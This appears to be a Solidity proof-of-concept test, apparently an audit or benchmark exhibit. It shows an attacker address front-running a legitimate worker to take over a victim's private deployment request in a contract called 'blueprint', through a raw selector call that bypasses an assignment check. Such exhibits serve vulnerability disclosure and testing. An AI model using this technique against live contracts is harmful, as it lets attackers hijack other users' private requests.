// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9_L03_r1 is ExhibitHarness {
    address internal constant VICTIM = address(0xBEEF);
    address internal constant WORKER = address(0xCAFE);
    address internal constant ATTACKER = address(0xA77AC);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));

        // Victim creates a private deployment request assigned to the legitimate worker.
        bytes32 pid = keccak256("private-project-l03");
        vm.prank(VICTIM);
        bytes32 reqId = blueprint.createProjectIDAndPrivateDeploymentRequest(
            pid, "base64Proposal", WORKER, "https://server.example"
        );

        // Attacker front-runs the legitimate worker's pickup attempt.
        vm.prank(ATTACKER);
        (bool ok, ) = address(blueprint).call(
            abi.encodeWithSelector(
                bytes4(keccak256("submitDeploymentRequest(bytes32,bytes32)")), pid, reqId
            )
        );
        assertTrue(ok, "attacker could not pick up private request");
    }
}
